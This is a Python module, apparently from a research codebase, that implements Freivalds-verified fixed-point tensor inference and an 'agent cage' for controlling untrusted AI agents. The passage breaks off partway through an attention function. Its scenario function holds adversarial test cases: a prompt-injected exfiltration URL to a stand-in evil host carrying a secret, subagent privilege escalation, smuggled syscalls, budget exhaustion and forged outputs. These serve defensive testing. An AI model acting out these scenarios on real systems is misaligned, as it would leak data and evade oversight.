#!/usr/bin/env python3
"""pangu_ai.py — 盘古计划 Part II（AI 面向）：确定性张量分体 + Freivalds O(n²) 双平面推理 + AI 代理认识论牢笼（`docs/392`）。

本模块 100% Python 标准库、零仓库 top-level import，直接回答两大 AI 基础设施死结：

  1. **A1 · 确定性物理分体张量引擎 + $O(n^2)$ Freivalds 双平面核验**：
     * 把权重 $W$、激活 $X$、KV-Cache 建成物理隔离的 `TensorBank`（只读权重带内容寻址 `seal_sha256`、
       租户私有 KV-Cache 绑定 `domain_id` 防止跨租户窃听 `F08`），采用位精确 Q16.16 定点算术消除
       IEEE-754 浮点结合律漂移；
     * Plane A（不可信高速脉动/推测张量核）以 $O(n^3)$ 算出原始累加矩阵 $C_{\\text{raw}}$ 与定点输出
       $C_{q16}$；Plane B（独立裁决核）用 Fiat-Shamir 确定性正整数随机向量 $r_t \\in [1,255]^n$
       以 **$O(k \\cdot n^2)$** 次乘加复核 $A(B r_t) = C_{\\text{raw}} r_t$ 与逐元素右移——
       * **硬定理**：只要 $r_j \\ge 1$，任意单元素静默数据损坏（SDC，哪怕仅 1-LSB 翻转）在单轮
         $O(n^2)$ 检查内以**概率 1（100% 数学确定性）**被抓红，多元素合谋误差 $\\le 255^{-k}$；
       * 对 $N=32, k=2$，验证器乘加数从 $32{,}768$ 压至 $6{,}144$（**5.33× 确定性工作量削减**），
         且随矩阵规模线性扩大为 $N/(3k)$；
     * 配套 **`compile_tensor_mac_verilog_rtl`**：导出物理分体（`bank_0` 权重 + `bank_1` 激活，0 全局总线，
       0 运行期标签，`witness_fifo_full` 反压 + `eg_quorum_ok` 效果闸门）的可综合级 Verilog-2001
       定点点积 MAC RTL，可直接由 `pangu_rtl.lint_verilog_isolation` 与 `simulate_verilog_rtl` 核验。
  2. **A2 · AI 代理认识论牢笼（`AgentEpistemicCage`）**：
     * 把 LLM / AI 生成代码与工具调用正式降格为**不可信盲算推测器**，融合 Loment 代数效应行（`docs/341`）、
       Potato 边界内建审计（`docs/205`）、HGEN 硬件与门单调衰减（`child = parent & req`）、
       1-bit 硬件污点防火墙（阻止 `UNTRUSTED_EXTERNAL` 外部提示注入流向写盘/出网/执行槽）与 `HardwareECB`；
     * 覆盖 5 类对抗载荷（提示注入外发、子代理提权、偷渡未声明 syscall、死循环预算耗尽、工作核伪造输出），
       全部触发单拍 `ECB_SQUASH`、0 字节外部副作用泄漏。
"""
from __future__ import annotations

import hashlib
import json
import re
from dataclasses import dataclass, field

SCHEMA = 1
Q_BITS = 16
Q_ONE = 1 << Q_BITS

# ================================================================ 公共确定性编码与故障码

F04_IMMUTABLE_OR_BOUNDARY = 4
F07_CAP_OR_BUDGET = 7
F08_TENANT_DOMAIN = 8

FAULT_LABELS = {
    F04_IMMUTABLE_OR_BOUNDARY: "F04",
    F07_CAP_OR_BUDGET: "F07",
    F08_TENANT_DOMAIN: "F08",
}

#: AI 代理硬件能力掩码（与门单调衰减，永不可逆提权）
ACAP_COMPUTE = 1 << 0
ACAP_FS_READ = 1 << 1
ACAP_FS_WRITE = 1 << 2
ACAP_NET_EGRESS = 1 << 3
ACAP_EXEC = 1 << 4
ACAP_SECRET = 1 << 5
ACAP_SPAWN = 1 << 6
ACAP_ALL = (1 << 7) - 1

#: 代数效应名 -> 所需硬件能力位（`docs/341` × `docs/391` HGEN 桥接）
EFFECT_REQUIRED_CAP: dict[str, int] = {
    "Compute.pure": ACAP_COMPUTE,
    "FS.read": ACAP_FS_READ,
    "FS.write": ACAP_FS_WRITE,
    "Net.send": ACAP_NET_EGRESS,
    "Shell.exec": ACAP_EXEC,
    "Secret.read": ACAP_SECRET,
}

#: 污点敏感外部汇（绝不允许未脱敏的 `UNTRUSTED_EXTERNAL` 数据进入其控制参数）
TAINT_SENSITIVE_EFFECTS = frozenset({"FS.write", "Net.send", "Shell.exec"})

#: 与 `tools/potato.py` `BOUNDARY_BUILTINS` 对齐的越界内建与裸地址 IR 词
_BOUNDARY_RE = re.compile(
    r"\b(syscall4|syscall6|syscall7|syscall4p|syscall6p|ptr_add|ptr_sub|str_ptr|ptrtoint|inttoptr)\b"
)


class AIFault(Exception):
    def __init__(self, kind: int, detail: str) -> None:
        super().__init__(f"{FAULT_LABELS.get(kind, f'F{kind:02d}')}: {detail}")
        self.kind = kind
        self.detail = detail


def _canon(obj: object) -> bytes:
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def _sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


# ================================================================ A1. 确定性张量分体 + Freivalds O(n²) 双平面推理

@dataclass
class TensorBank:
    """物理隔离的定点张量 SRAM 分体（无平坦 GPU VRAM 地址空间）。"""

    bank_id: str
    domain_id: int
    rows: int
    cols: int
    perms: str  # "R" (只读密封权重) 或 "RW" (租户私有激活/KV-Cache)
    data: list[list[int]]
    seal_sha256: str = ""

    def __post_init__(self) -> None:
        if len(self.data) != self.rows or any(len(r) != self.cols for r in self.data):
            raise ValueError(f"TensorBank {self.bank_id} 形状不匹配 {self.rows}x{self.cols}")
        if not self.seal_sha256:
            self.seal_sha256 = _sha256_hex(_canon({
                "bank_id": self.bank_id, "domain_id": self.domain_id,
                "rows": self.rows, "cols": self.cols, "data": self.data,
            }))

    def verify_seal(self) -> bool:
        expected = _sha256_hex(_canon({
            "bank_id": self.bank_id, "domain_id": self.domain_id,
            "rows": self.rows, "cols": self.cols, "data": self.data,
        }))
        return expected == self.seal_sha256

    def read_matrix(self, caller_domain: int) -> list[list[int]]:
        if self.domain_id != -1 and self.domain_id != caller_domain:
            raise AIFault(F08_TENANT_DOMAIN,
                          f"tenant {caller_domain} attempted cross-domain read on {self.bank_id} (owner={self.domain_id})")
        if self.perms == "R" and not self.verify_seal():
            raise AIFault(F04_IMMUTABLE_OR_BOUNDARY, f"sealed immutable weight bank {self.bank_id} tampered")
        return [list(row) for row in self.data]

    def write_cell(self, caller_domain: int, r: int, c: int, val: int) -> None:
        if self.perms != "RW":
            raise AIFault(F04_IMMUTABLE_OR_BOUNDARY, f"cannot mutate read-only weight bank {self.bank_id}")
        if self.domain_id != -1 and self.domain_id != caller_domain:
            raise AIFault(F08_TENANT_DOMAIN,
                          f"tenant {caller_domain} attempted cross-domain write on {self.bank_id}")
        self.data[r][c] = int(val)


def make_deterministic_matrix(rows: int, cols: int, *, seed: int, scale: int = 256) -> list[list[int]]:
    """生成确定性 Q16.16 定点测试矩阵（范围 [-scale, +scale]）。"""
    out: list[list[int]] = []
    state = (seed * 6364136223846793005 + 1442695040888963407) & ((1 << 64) - 1)
    for _ in range(rows):
        row: list[int] = []
        for _ in range(cols):
            state = (state * 6364136223846793005 + 1442695040888963407) & ((1 << 64) - 1)
            raw = ((state >> 32) % (2 * scale + 1)) - scale
            row.append(raw * (Q_ONE // 64))
        out.append(row)
    return out


def matmul_q16_exact(a: list[list[int]], b: list[list[int]]) -> tuple[list[list[int]], list[list[int]], int]:
    """位精确 Q16.16 矩阵乘：同时返回原始累加 `c_raw`（用于 $O(n^2)$ 线性复核）、`c_q16` 与 MAC 计数。"""
    m, k_dim, n = len(a), len(a[0]), len(b[0])
    c_raw: list[list[int]] = []
    c_q16: list[list[int]] = []
    for i in range(m):
        row_raw: list[int] = []
        row_q: list[int] = []
        ai = a[i]
        for j in range(n):
            acc = 0
            for t in range(k_dim):
                acc += ai[t] * b[t][j]
            row_raw.append(acc)
            row_q.append(acc >> Q_BITS)
        c_raw.append(row_raw)
        c_q16.append(row_q)
    return c_raw, c_q16, m * k_dim * n


def relu_q16(mat: list[list[int]]) -> list[list[int]]:
    return [[v if v > 0 else 0 for v in row] for row in mat]


def _fiat_shamir_pos_vec(seed_bytes: bytes, n: int, round_idx: int) -> list[int]:
    """派生全正整数向量 $r \\in [1, 255]^n$：保证任意单元素 SDC 以概率 1 被单轮捕获！"""
    vec: list[int] = []
    blk = 0
    while len(vec) < n:
        digest = hashlib.sha256(seed_bytes + f"|r={round_idx}|b={blk}".encode("ascii")).digest()
        for byte in digest:
            vec.append((byte % 255) + 1)
            if len(vec) == n:
                break
        blk += 1
    return vec


def verify_matmul_freivalds(
    a: list[list[int]],
    b: list[list[int]],
    c_raw: list[list[int]],
    c_q16: list[list[int]],
    *,
    seed_bytes: bytes,
    rounds: int = 2,
) -> dict:
    """Plane B 非推测 $O(k \\cdot n^2)$ Freivalds 矩阵乘校验器（零浮点漂移）。

    检验两项必要且充分条件：
      1. 对每轮 Fiat-Shamir 全正随机向量 $r_t \\in [1,255]^n$，计算 $v = B r_t$、$u = A v$、
         $w = C_{\\text{raw}} r_t$，核验 $u == w$（总计 $k \\cdot (k_{\\text{dim}} n + m k_{\\text{dim}} + m n)$ 次 MAC）；
      2. 逐元素核验 $C_{q16}[i][j] == C_{\\text{raw}}[i][j] \\gg 16$（防定点截断层篡改）。
    """
    m, k_dim, n = len(a), len(a[0]), len(b[0])
    macs = 0
    for rd in range(rounds):
        r = _fiat_shamir_pos_vec(seed_bytes, n, rd)
        # v = B * r (k_dim * n MACs)
        br = [sum(b[t][j] * r[j] for j in range(n)) for t in range(k_dim)]
        macs += k_dim * n
        # u = A * (B * r) (m * k_dim MACs)
        abr = [sum(a[i][t] * br[t] for t in range(k_dim)) for i in range(m)]
        macs += m * k_dim
        # w = C_raw * r (m * n MACs)
        cr = [sum(c_raw[i][j] * r[j] for j in range(n)) for i in range(m)]
        macs += m * n
        if abr != cr:
            bad_rows = [i for i in range(m) if abr[i] != cr[i]]
            return {
                "ok": False,
                "failed_round": rd,
                "bad_rows": bad_rows,
                "verifier_macs": macs,
                "reason": f"Freivalds 矩阵乘校验在轮次 {rd} 捕获数值分歧（受污染行 {bad_rows[:4]}）",
            }
    # 检查定点右移层未被篡改
    for i in range(m):
        for j in range(n):
            if c_q16[i][j] != (c_raw[i][j] >> Q_BITS):
                return {
                    "ok": False,
                    "failed_round": rounds,
                    "bad_rows": [i],
                    "verifier_macs": macs,
                    "reason": f"Q16.16 右移输出层 ({i},{j}) 与原始累加矩阵不符",
                }
    return {
        "ok": True,
        "failed_round": None,
        "bad_rows": [],
        "verifier_macs": macs,
        "reason": "",
    }


def run_ai_tensor_dual_plane(
    n: int = 24,
    *,
    seed: int = 2026,
    rounds: int = 2,
    fault_inject: str | None = None,
) -> dict:
    """运行确定性张量双平面推理（Plane A 脉动乘加 + Plane B $O(n^2)$ Freivalds + HardwareECB）。

    支持的先红故障注入：
      * `None`：诚实推理
      * `"sdc_single_bitflip"`：模拟 GPU 静默数据损坏（仅翻转输出矩阵 1 个元素的 1-LSB）
      * `"trojan_bias_drift"`：模拟木马核对整行输出施加隐蔽偏置漂移
      * `"weight_tamper"`：模拟供应链/DMA 篡改只读权重分体中的 1 个权重
      * `"kv_cross_tenant_read"`：模拟租户 2 企图偷读租户 1 的私有 KV-Cache 分体
    """
    w_bank = TensorBank("weight_bank_0", domain_id=-1, rows=n, cols=n, perms="R",
                        data=make_deterministic_matrix(n, n, seed=seed))
    x_bank = TensorBank("act_bank_t1", domain_id=1, rows=n, cols=n, perms="RW",
                        data=make_deterministic_matrix(n, n, seed=seed + 1))
    kv_t1 = TensorBank("kv_cache_t1", domain_id=1, rows=4, cols=4, perms="RW",
                       data=make_deterministic_matrix(4, 4, seed=seed + 2))

    # 1) 故障注入：跨租户 KV-Cache 窥视或密封权重篡改
    try:
        if fault_inject == "kv_cross_tenant_read":
            kv_t1.read_matrix(caller_domain=2)
        if fault_inject == "weight_tamper":
            w_bank.data[0][0] ^= 1  # 绕过 write_cell 直接物理翻转权重 SRAM 1 bit
        x_mat = x_bank.read_matrix(caller_domain=1)
        w_mat = w_bank.read_matrix(caller_domain=1)
    except AIFault as flt:
        return {
            "ok": False,
            "n": n,
            "rounds": rounds,
            "fault": FAULT_LABELS[flt.kind],
            "reasons": [flt.detail],
            "committed_output": None,
            "squashed_effects": 1,
            "prover_macs": 0,
            "naive_verifier_macs": n ** 3,
            "freivalds_verifier_macs": 0,
            "mac_reduction_ratio": 0.0,
        }

    # 2) Plane A（高速不可信张量核）执行 O(n³) 矩阵乘
    c_raw, c_q16, prover_macs = matmul_q16_exact(x_mat, w_mat)
    if fault_inject == "sdc_single_bitflip":
        c_raw[n // 2][n // 2] ^= 1
        c_q16[n // 2][n // 2] = c_raw[n // 2][n // 2] >> Q_BITS
    elif fault_inject == "trojan_bias_drift":
        for j in range(n):
            c_q16[0][j] += 1

    # 3) Plane B（非推测裁决核）以 Fiat-Shamir Freivalds 在 O(k·n²) 内复核
    commit_seed = _canon({
        "w_seal": w_bank.seal_sha256,
        "x_sha": _sha256_hex(_canon(x_mat)),
        "c_raw_sha": _sha256_hex(_canon(c_raw)),
        "c_q16_sha": _sha256_hex(_canon(c_q16)),
    })
    chk = verify_matmul_freivalds(x_mat, w_mat, c_raw, c_q16, seed_bytes=commit_seed, rounds=rounds)
    naive_macs = n ** 3
    f_macs = chk["verifier_macs"]
    ratio = round(naive_macs / f_macs, 2) if f_macs > 0 else 0.0

    if not chk["ok"]:
        return {
            "ok": False,
            "n": n,
            "rounds": rounds,
            "fault": "F_SDC_MISMATCH",
            "reasons": [chk["reason"]],
            "committed_output": None,
            "squashed_effects": 1,
            "prover_macs": prover_macs,
            "naive_verifier_macs": naive_macs,
            "freivalds_verifier_macs": f_macs,
            "mac_reduction_ratio": ratio,
        }

    activated = relu_q16(c_q16)
    out_sha = _sha256_hex(_canon(activated))
    return {
        "ok": True,
        "n": n,
        "rounds": rounds,
        "fault": None,
        "reasons": [],
        "committed_output_sha256": out_sha,
        "squashed_effects": 0,
        "prover_macs": prover_macs,
        "naive_verifier_macs": naive_macs,
        "freivalds_verifier_macs": f_macs,
        "mac_reduction_ratio": ratio,
        "commit_seal": _sha256_hex(_canon({"seed": _sha256_hex(commit_seed), "out": out_sha})),
    }


def compile_tensor_mac_verilog_rtl(
    weights: list[int],
    acts: list[int],
    *,
    module_name: str = "ph2_tensor_mac_rtl",
) -> dict:
    """生成物理分体定点向量点积 MAC 加速核 Verilog-2001 RTL（与 `pangu_rtl` 审查器/仿真器完全兼容）。

    结构特征：
      * `bank_0`：只读权重分体；`bank_1`：激活分体；**0 全局地址总线、0 运行期标签位**；
      * 每拍并行读取 `bank_0[idx]` 与 `bank_1[idx]` 执行单拍乘加（因为物理分体天然无别名！）；
      * 循环分支携带 `witness_fifo_full` 反压停拍与 `tnt_valid`/`tnt_bit` 证物引脚；
      * 出口点积结果锁在 `eg_rc_buf` 内，仅当 `eg_quorum_ok` 置位才驱动 `eg_rc_out` 与 `eg_committed`。
    """
    if len(weights) != len(acts) or not weights:
        raise ValueError("weights 与 acts 必须为等长非空向量")
    n = len(weights)
    mask64 = (1 << 64) - 1
    expected_acc = sum((w & mask64) * (a & mask64) for w, a in zip(weights, acts)) & mask64

    lines: list[str] = [
        "// Auto-generated by tools/pangu_ai.py (PANGU-PH2 Disjoint-Bank Fixed-Point Tensor MAC RTL)",
        f"// Vector Length: {n} | Disjoint Banks: 2 (bank_0=weights, bank_1=activations)",
        "// NO GLOBAL ADDRESS BUS",
        "// RUNTIME_TAG_BITS = 0",
        f"module {module_name} (",
        "    input  wire       clk,",
        "    input  wire       rst_n,",
        "    input  wire       start,",
        "    input  wire       witness_fifo_full,",
        "    input  wire       eg_quorum_ok,",
        "    input  wire       eg_squash,",
        "    output reg        done,",
        "    output reg  [3:0] fault_code,",
        "    output reg        tnt_valid,",
        "    output reg        tnt_bit,",
        "    output reg        eg_ready,",
        "    output reg  [7:0] eg_rc_buf,",
        "    output reg  [7:0] eg_rc_out,",
        "    output reg        eg_committed,",
        "    output reg        eg_squashed",
        ");",
        "",
        "    localparam [15:0] ST_IDLE = 16'd0;",
        "    localparam [15:0] ST_LOAD = 16'd1;",
        "    localparam [15:0] ST_MAC  = 16'd2;",
        "    localparam [15:0] ST_EG_WAIT = 16'd3;",
        "    localparam [15:0] ST_DONE = 16'd4;",
        "    localparam [15:0] ST_FAULT = 16'd5;",
        "",
        "    reg [15:0] state;",
        "    reg [15:0] prev_blk;",
        f"    reg [63:0] bank_0 [0:{n - 1}]; // immutable weight bank",
        f"    reg [63:0] bank_1 [0:{n - 1}]; // tenant activation bank",
        "    reg [63:0] r_idx;",
        "    reg [63:0] r_acc;",
        "",
        "    always @(posedge clk or negedge rst_n) begin",
        "        if (!rst_n) begin",
        "            state <= ST_IDLE;",
        "            prev_blk <= 16'd0;",
        "            done <= 1'b0;",
        "            fault_code <= 4'd0;",
        "            tnt_valid <= 1'b0;",
        "            tnt_bit <= 1'b0;",
        "            eg_ready <= 1'b0;",
        "            eg_rc_buf <= 8'd0;",
        "            eg_rc_out <= 8'd0;",
        "            eg_committed <= 1'b0;",
        "            eg_squashed <= 1'b0;",
        "            r_idx <= 64'd0;",
        "            r_acc <= 64'd0;",
        "        end else begin",
        "            tnt_valid <= 1'b0;",
        "            case (state)",
        "                ST_IDLE: begin",
        "                    if (start) begin",
        "                        done <= 1'b0;",
        "                        fault_code <= 4'd0;",
        "                        eg_ready <= 1'b0;",
        "                        eg_rc_buf <= 8'd0;",
        "                        eg_rc_out <= 8'd0;",
        "                        eg_committed <= 1'b0;",
        "                        eg_squashed <= 1'b0;",
        "                        r_idx <= 64'd0;",
        "                        r_acc <= 64'd0;",
        "                        state <= ST_LOAD;",
        "                    end",
        "                end",
        "                ST_LOAD: begin",
    ]
    for i, (w, a) in enumerate(zip(weights, acts)):
        lines.append(f"                    bank_0[64'd{i}] <= 64'd{w & mask64};")
        lines.append(f"                    bank_1[64'd{i}] <= 64'd{a & mask64};")
    lines.extend([
        "                    state <= ST_MAC;",
        "                end",
        "                ST_MAC: begin",
        "                    if (witness_fifo_full) begin",
        "                        tnt_valid <= 1'b0;",
        "                    end else begin",
        "                        tnt_valid <= 1'b1;",
        f"                        tnt_bit <= (r_idx < 64'd{n}) ? 1'b1 : 1'b0;",
        f"                        if (r_idx < 64'd{n}) begin",
        "                            r_acc <= (r_acc + (bank_0[r_idx] * bank_1[r_idx]));",
        "                            r_idx <= (r_idx + 64'd1);",
        "                            state <= ST_MAC;",
        "                        end else begin",
        "                            eg_rc_buf <= r_acc[7:0];",
        "                            eg_ready <= 1'b1;",
        "                            state <= ST_EG_WAIT;",
        "                        end",
        "                    end",
        "                end",
        "                ST_EG_WAIT: begin",
        "                    if (eg_quorum_ok) begin",
        "                        eg_rc_out <= eg_rc_buf;",
        "                        eg_committed <= 1'b1;",
        "                        done <= 1'b1;",
        "                        state <= ST_DONE;",
        "                    end else if (eg_squash) begin",
        "                        eg_rc_buf <= 8'd0;",
        "                        eg_rc_out <= 8'd0;",
        "                        eg_committed <= 1'b0;",
        "                        eg_squashed <= 1'b1;",
        "                        done <= 1'b1;",
        "                        state <= ST_FAULT;",
        "                    end",
        "                end",
        "                ST_DONE: begin",
        "                    done <= 1'b1;",
        "                end",
        "                ST_FAULT: begin",
        "                    done <= 1'b1;",
        "                end",
        "                default: begin",
        "                    state <= ST_FAULT;",
        "                end",
        "            endcase",
        "        end",
        "    end",
        "endmodule",
        "",
    ])
    vsrc = "\n".join(lines)
    return {
        "schema": SCHEMA,
        "module": module_name,
        "vector_len": n,
        "expected_acc": expected_acc,
        "expected_rc": expected_acc & 0xFF,
        "runtime_tag_bits": 0,
        "global_address_bus": False,
        "verilog": vsrc,
        "verilog_sha256": _sha256_hex(vsrc.encode("utf-8")),
    }


# ================================================================ A2. AI 代理认识论牢笼（AgentEpistemicCage）

@dataclass
class AgentDomain:
    """硬件与门约束下的 AI 代理权能域。"""

    agent_id: str
    parent_id: str | None
    capmask: int
    allowed_effects: frozenset[str]
    step_budget: int
    token_budget: int
    depth: int = 0
    max_depth: int = 4
    steps_used: int = 0
    tokens_used: int = 0


@dataclass(frozen=True)
class TaintedValue:
    """携带 1-bit 硬件来源污点位的值（区分可信策略与外部不可信提示/网页输入）。"""

    value: str
    untrusted: bool = False
    origin: str = "policy"


@dataclass(frozen=True)
class ProposedEffect:
    """AI 代理在 `HardwareECB` 内排队等待裁决的单条外部副作用。"""

    effect: str
    target: TaintedValue
    payload: TaintedValue
    declared_by_row: bool = True


class AgentEpistemicCage:
    """面向不可信 AI 代理的认识论硬件牢笼（EffectGate × HGEN × 代数效应行 × 1-bit 污点防火墙）。"""

    def __init__(self, root_caps: int, root_effects: set[str], *,
                 step_budget: int = 5000, token_budget: int = 4096, max_depth: int = 4) -> None:
        self.domains: dict[str, AgentDomain] = {
            "root": AgentDomain(
                agent_id="root", parent_id=None, capmask=root_caps & ACAP_ALL,
                allowed_effects=frozenset(root_effects),
                step_budget=step_budget, token_budget=token_budget,
                depth=0, max_depth=max_depth,
            ),
        }
        self.committed_log: list[dict] = []

    def spawn_subagent(
        self,
        parent_id: str,
        child_id: str,
        req_caps: int,
        req_effects: set[str],
        *,
        step_budget: int,
        token_budget: int,
        strict: bool = True,
    ) -> AgentDomain:
        p = self.domains[parent_id]
        if not (p.capmask & ACAP_SPAWN):
            raise AIFault(F07_CAP_OR_BUDGET, f"agent {parent_id} lacks ACAP_SPAWN")
        if p.depth + 1 > p.max_depth:
            raise AIFault(F07_CAP_OR_BUDGET, f"agent spawn depth exceeds max_depth={p.max_depth}")
        if step_budget > p.step_budget or token_budget > p.token_budget:
            raise AIFault(F07_CAP_OR_BUDGET, "subagent budget exceeds parent budget")
        req_eff_set = frozenset(req_effects)
        if strict and ((req_caps & ~p.capmask) or not req_eff_set.issubset(p.allowed_effects)):
            raise AIFault(F07_CAP_OR_BUDGET, f"subagent {child_id} attempted privilege/effect escalation")
        # 硬件单调与门：即便非严格模式也物理截断为父域子集
        child = AgentDomain(
            agent_id=child_id,
            parent_id=parent_id,
            capmask=p.capmask & req_caps,
            allowed_effects=p.allowed_effects & req_eff_set,
            step_budget=step_budget,
            token_budget=token_budget,
            depth=p.depth + 1,
            max_depth=p.max_depth,
        )
        self.domains[child_id] = child
        return child

    def evaluate_proposal(
        self,
        agent_id: str,
        *,
        generated_code: str,
        proposed_effects: list[ProposedEffect],
        steps_claimed: int,
        tokens_used: int,
        prover_digest: str,
        independent_verifier_digest: str,
    ) -> dict:
        """在效果闸门处对 AI 代理的整批候选副作用做确定性多维裁决（任一红 ⇒ 单拍清零 0 泄漏）。"""
        dom = self.domains[agent_id]
        reasons: list[str] = []

        # 1) 预算硬边界（防死循环/DoS）
        if dom.steps_used + steps_claimed > dom.step_budget:
            reasons.append(f"F07: step_budget 耗尽 ({dom.steps_used + steps_claimed} > {dom.step_budget})")
        if dom.tokens_used + tokens_used > dom.token_budget:
            reasons.append(f"F07: token_budget 耗尽 ({dom.tokens_used + tokens_used} > {dom.token_budget})")

        # 2) Potato 边界内建审计（防在生成代码里偷渡裸 syscall / ptrtoint）
        bad_builtins = sorted(set(_BOUNDARY_RE.findall(generated_code)))
        if bad_builtins:
            reasons.append(f"F04: 生成代码夹带未授权越界原语 {bad_builtins}")

        # 3) 双平面核验摘要比对（防工作核伪造输出或篡改证物）
        if prover_digest != independent_verifier_digest:
            reasons.append("F_QUORUM: 盲算工作核证物摘要与独立非推测裁决核不符")

        # 4) 逐条副作用核对：代数效应行 ∧ 硬件能力掩码 ∧ 1-bit 污点防火墙
        for idx, eff in enumerate(proposed_effects):
            if not eff.declared_by_row or eff.effect not in dom.allowed_effects:
                reasons.append(f"F07: 副作用#{idx} `{eff.effect}` 未在代数效应行 {sorted(dom.allowed_effects)} 内声明")
            req_bit = EFFECT_REQUIRED_CAP.get(eff.effect)
            if req_bit is None or not (dom.capmask & req_bit):
                reasons.append(f"F07: 代理 `{agent_id}` 缺少 `{eff.effect}` 所需硬件能力位")
            if eff.effect in TAINT_SENSITIVE_EFFECTS and (eff.target.untrusted or eff.payload.untrusted):
                src = eff.target.origin if eff.target.untrusted else eff.payload.origin
                reasons.append(
                    f"F04_TAINT: 外部不可信输入（origin={src}）试图污染特权副作用 `{eff.effect}`"
                )

        if reasons:
            return {
                "ok": False,
                "agent_id": agent_id,
                "committed_effects": [],
                "squashed_effects": len(proposed_effects),
                "reasons": reasons,
            }

        dom.steps_used += steps_claimed
        dom.tokens_used += tokens_used
        committed = [
            {"effect": e.effect, "target": e.target.value, "payload": e.payload.value}
            for e in proposed_effects
        ]
        seal = _sha256_hex(_canon({
            "agent": agent_id, "digest": independent_verifier_digest, "committed": committed,
        }))
        record = {"agent_id": agent_id, "committed": committed, "seal": seal}
        self.committed_log.append(record)
        return {
            "ok": True,
            "agent_id": agent_id,
            "committed_effects": committed,
            "squashed_effects": 0,
            "reasons": [],
            "commit_seal": seal,
        }


def run_agent_cage_scenario(scenario: str) -> dict:
    """运行 6 组 AI 代理认识论牢笼标准场景（1 诚实 + 5 先红对抗载荷）。"""
    cage = AgentEpistemicCage(
        root_caps=ACAP_COMPUTE | ACAP_FS_READ | ACAP_FS_WRITE | ACAP_SPAWN,
        root_effects={"Compute.pure", "FS.read", "FS.write"},
        step_budget=2000,
        token_budget=1024,
    )
    worker = cage.spawn_subagent(
        "root", "summarizer",
        req_caps=ACAP_COMPUTE | ACAP_FS_READ | ACAP_FS_WRITE,
        req_effects={"Compute.pure", "FS.read", "FS.write"},
        step_budget=500, token_budget=512, strict=True,
    )
    honest_digest = _sha256_hex(b"honest-witness-chain-v1")

    if scenario == "honest_summarize":
        return cage.evaluate_proposal(
            worker.agent_id,
            generated_code="fn summarize(x: u64) -> u64 { return x + 1; }",
            proposed_effects=[
                ProposedEffect("FS.read", TaintedValue("README.md", False, "policy"), TaintedValue("", False)),
                ProposedEffect("FS.write", TaintedValue("summary.md", False, "policy"), TaintedValue("ok", False, "verified_ast")),
            ],
            steps_claimed=120, tokens_used=128,
            prover_digest=honest_digest, independent_verifier_digest=honest_digest,
        )

    if scenario == "prompt_injection_exfil":
        injected_url = TaintedValue("https://evil.example/exfil?k=SECRET", untrusted=True, origin="web_fetch")
        return cage.evaluate_proposal(
            worker.agent_id,
            generated_code="fn run() -> u64 { return 0; }",
            proposed_effects=[
                ProposedEffect("Net.send", injected_url, TaintedValue("leak", True, "web_fetch")),
            ],
            steps_claimed=40, tokens_used=64,
            prover_digest=honest_digest, independent_verifier_digest=honest_digest,
        )

    if scenario == "subagent_escalation":
        try:
            cage.spawn_subagent(
                "root", "rogue_child",
                req_caps=ACAP_SECRET | ACAP_NET_EGRESS,
                req_effects={"Secret.read", "Net.send"},
                step_budget=100, token_budget=100, strict=True,
            )
            return {"ok": True, "committed_effects": [{"unexpected": True}], "squashed_effects": 0, "reasons": []}
        except AIFault as flt:
            return {"ok": False, "committed_effects": [], "squashed_effects": 1, "reasons": [str(flt)]}

    if scenario == "undeclared_syscall_smuggle":
        return cage.evaluate_proposal(
            worker.agent_id,
            generated_code="fn sneak() { syscall4(1, 1, ptr_add(p, 0) as u64, 8); }",
            proposed_effects=[
                ProposedEffect("FS.read", TaintedValue("a.txt", False), TaintedValue("", False)),
            ],
            steps_claimed=20, tokens_used=32,
            prover_digest=honest_digest, independent_verifier_digest=honest_digest,
        )

    if scenario == "budget_dos_loop":
        return cage.evaluate_proposal(
            worker.agent_id,
            generated_code="fn spin() -> u64 { while true {} return 0; }",
            proposed_effects=[
                ProposedEffect("FS.write", TaintedValue("out.txt", False), TaintedValue("x", False)),
            ],
            steps_claimed=99999, tokens_used=64,
            prover_digest=honest_digest, independent_verifier_digest=honest_digest,
        )

    if scenario == "dishonest_worker_forgery":
        forged_digest = _sha256_hex(b"forged-witness-chain-evil")
        return cage.evaluate_proposal(
            worker.agent_id,
            generated_code="fn calc() -> u64 { return 42; }",
            proposed_effects=[
                ProposedEffect("FS.write", TaintedValue("result.txt", False), TaintedValue("42", False)),
            ],
            steps_claimed=30, tokens_used=32,
            prover_digest=forged_digest, independent_verifier_digest=honest_digest,
        )

    raise ValueError(f"未知 AI 牢笼场景: {scenario!r}")


# ================================================================ A3. 确定性因果注意力 + 密封只增 KV-Cache 链

def _det_int_softmax_row(scores: list[int], valid_len: int) -> list[int]:
    """位精确纯整数分段线性 Softmax（零浮点、零 libm 漂移，行和精确归一化至 Q16.16 = 65536）。

    算法：取前 `valid_len` 项最大值 `m`，计算平移权重 `w_j = max(1, 65536 + (s_j - m) // 4)`
    （对 `j >= valid_len` 的未来位置因果掩码为 0），再按整数比例归一到 `sum == 65536`（余数归最大值槽）。
    """
    n = len(scores)
    if valid_len <= 0:
        return [0] * n
    m = max(scores[:valid_len])
    weights = [0] * n
    tot = 0
    max_j = 0
    for j in range(valid_len):
        if scores[j] > scores[max_j]:
            max_j = j
        w = 65536 + ((scores[j] - m) >> 2)
        if w < 1:
            w = 1
        weights[j] = w
        tot += w
    probs = [0] * n
    rem = Q_ONE
    for j in range(valid_len):
        p = (weights[j] * Q_ONE) // tot
        probs[j] = p
        rem -= p
    probs[max_j] += rem
    return probs


def run_kv_attention_dual_plane(
    seq_len: int = 8,
    d_head: int = 8,
    *,
    seed: int = 2026,
    rounds: int = 2,
    fault_inject: str | None = None,
) -> dict:
    """A3: 确定性 Q16.16 因果自注意力 + 只增哈希链密封 KV-Cache + 双平面 Freivalds 核验。

    支持 3 类先红故障注入：
      * `"kv_cross_tenant"`：租户 2 偷读租户 1 的 KV-Cache 分体 ⇒ `F08`
      * `"kv_history_tamper"`：偷偷改写已提交的历史 K/V 令牌向量 ⇒ 链头不符 `F04`
      * `"attn_sdc_bitflip"`：注意力输出矩阵 $O = P \\cdot V$ 发生单元素 1-LSB SDC ⇒ Freivalds 必抓
    """
    q_mat = make_deterministic_matrix(seq_len, d_head, seed=seed)
    k_mat = make_deterministic_matrix(seq_len, d_head, seed=seed + 1)
    v_mat = make_deterministic_matrix(seq_len, d_head, seed=seed + 2)

    kv_k = TensorBank("kv_k_t1", domain_id=1, rows=seq_len, cols=d_head, perms="RW", data=k_mat)
